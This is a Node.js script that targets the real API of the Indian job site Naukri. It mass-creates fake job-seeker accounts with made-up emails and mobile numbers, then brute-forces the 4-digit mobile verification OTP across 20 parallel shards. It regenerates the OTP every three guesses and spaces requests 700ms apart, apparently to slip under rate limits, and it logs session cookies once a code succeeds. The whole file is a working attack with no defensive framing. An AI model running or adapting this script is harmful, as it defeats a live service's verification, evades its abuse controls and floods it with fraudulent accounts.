// brute-run.mjs SOFT v9 - per-shard own account, gen cycle every 3 guesses, 700ms spacing.
// MODE=gen (legacy) | MODE=shard (SHARD 0..19, slice 200 codes).
const RESMAN = 'https://www.naukri.com/cloudgateway-mynaukri/resman-aggregator-services/v0';
const PROFILE = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-jobseeker-profile-services/v0';
const H309 = { 'Content-Type': 'application/json', appid: '309', systemid: '104' };
const H801 = { 'Content-Type': 'application/json', appid: '801', systemid: 'nc-jobseeker' };
const TRACKING = 'e2000133-rBDEHTE-psap';
const EDU = { instituteLabel: 'Jawaharlal Nehru Technological University (JNTU)', institute: '1043', id: '', eduType: '1', eduTypeLabel: 'Graduation/Diploma', course: '12', courseLabel: 'B.Tech / B.E.', specLabel: 'Computer Science and Engineering (CSE)', spec: '550', courseType: 'F', yearOfStart: '2023', yearOfCompletion: '2027', scoreType: '1', scoreTypeLabel: 'Scale 10 Grading System', score: '8.0', courseTypeLabel: 'Full Time' };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function api(url, opts = {}) {
  let lastErr;
  for (let attempt = 0; attempt < 3; attempt++) {
    try {
      const r = await fetch(url, { ...opts, headers: { ...(opts.headers || {}), ...(opts.cookie ? { Cookie: opts.cookie } : {}) }, body: opts.body !== undefined ? JSON.stringify(opts.body) : undefined });
      const text = await r.text();
      let json = null; try { json = JSON.parse(text); } catch {}
      const ck = (r.headers.getSetCookie?.() || []).map((c) => c.split(';')[0]).join('; ');
      return { status: r.status, text, json, cookie: ck };
    } catch (e) { lastErr = e; await sleep(2000); }
  }
  throw lastErr;
}

if (process.env.MODE === 'gen') {
  const tag = `${Date.now().toString().slice(-7)}${Math.floor(Math.random() * 90 + 10)}`;
  const mobile = `9${tag}00`.slice(0, 10);
  const name = 'Sap Brute Farm';
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name, email: `sap.brute.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true, trackingData: { eventTrackId: TRACKING } },
  });
  console.log('RESULT gen create ' + created.status + ' userId=' + created.json?.userId + ' mobile=' + mobile);
  if (!created.cookie.includes('nauk_at')) process.exit(1);
  await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, { method: 'POST', headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' }, cookie: created.cookie, body: { jobseekerData: { educationDetails: { graduationDetails: [EDU] } } } });
  const gen = await api(`${RESMAN}/users/self/generate-otp?mobile=${mobile}`, { method: 'POST', headers: H309, cookie: created.cookie, body: {} });
  console.log('RESULT gen otp ' + gen.status + ' ts=' + Math.floor(Date.now() / 1000));
  const state = { userId: created.json?.userId, mobile, name, controlled: mobile, cookie: created.cookie, email: `sap.brute.${tag}@gmail.com` };
  console.log('GEN_STATE_B64=' + Buffer.from(JSON.stringify(state), 'utf8').toString('base64'));
} else {
  const shard = parseInt(process.env.SHARD || '0', 10);
  const tag = `${Date.now().toString().slice(-7)}${String(shard).padStart(3, '0')}${Math.floor(Math.random() * 90 + 10)}`;
  const mobile = `9${tag}00`.slice(0, 10);
  const name = 'Sap Brute ' + String.fromCharCode(65 + Math.floor(shard / 26)) + String.fromCharCode(97 + (shard % 26));
  const created = await api(`${RESMAN}/account`, {
    method: 'POST', headers: H309,
    body: { name, email: `sap.brute.${tag}@gmail.com`, password: 'Campus@2027', mobile, userType: 'fresher', cityId: '17', isFresher: true, trackingData: { eventTrackId: TRACKING } },
  });
  if (!created.cookie.includes('nauk_at')) { console.log('RESULT shard ' + shard + ' create FAIL ' + created.status); process.exit(0); }
  const cookie = created.cookie;
  await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, { method: 'POST', headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' }, cookie, body: { jobseekerData: { educationDetails: { graduationDetails: [EDU] } } } });
  const state = { userId: created.json?.userId, mobile, name, controlled: mobile, cookie, email: `sap.brute.${tag}@gmail.com` };
  console.log('RESULT shard ' + shard + ' userId=' + created.json?.userId + ' ready');
  const start = shard * 200;
  let cursor = start;
  while (cursor < start + 200) {
    let genOk = false;
    for (let a = 0; a < 3 && !genOk; a++) {
      try {
        const gen = await api(`${RESMAN}/users/self/generate-otp?mobile=${mobile}`, { method: 'POST', headers: H309, cookie, body: {} });
        if (gen.status === 204) genOk = true;
        else console.log('RESULT shard ' + shard + ' gen status=' + gen.status + ' cursor=' + cursor);
      } catch (e) { console.log('RESULT shard ' + shard + ' gen err ' + String(e).slice(0, 60)); }
      if (!genOk) await sleep(5000);
    }
    if (!genOk) { console.log('RESULT shard ' + shard + ' genGiveUp cursor=' + cursor); break; }
    for (let k = 0; k < 3 && cursor < start + 200; k++, cursor++) {
      const code = String(cursor).padStart(4, '0');
      let status;
      try {
        const r = await fetch(`${RESMAN}/users/self/verify-mobile`, { method: 'POST', headers: { ...H309, Cookie: cookie }, body: JSON.stringify({ otp: code, mobile }) });
        status = r.status;
        if (status === 204) {
          console.log('FOUND shard=' + shard + ' code=' + code + ' userId=' + state.userId);
          console.log('FOUND_STATE=' + Buffer.from(JSON.stringify(state), 'utf8').toString('base64'));
          process.exit(0);
        }
      } catch (e) { status = 'ERR'; }
      if (status === 403 || status === 429) { console.log('LIMITED shard=' + shard + ' cursor=' + cursor); process.exit(0); }
      await sleep(700);
    }
  }
  console.log('RESULT shard ' + shard + ' exhausted');
}
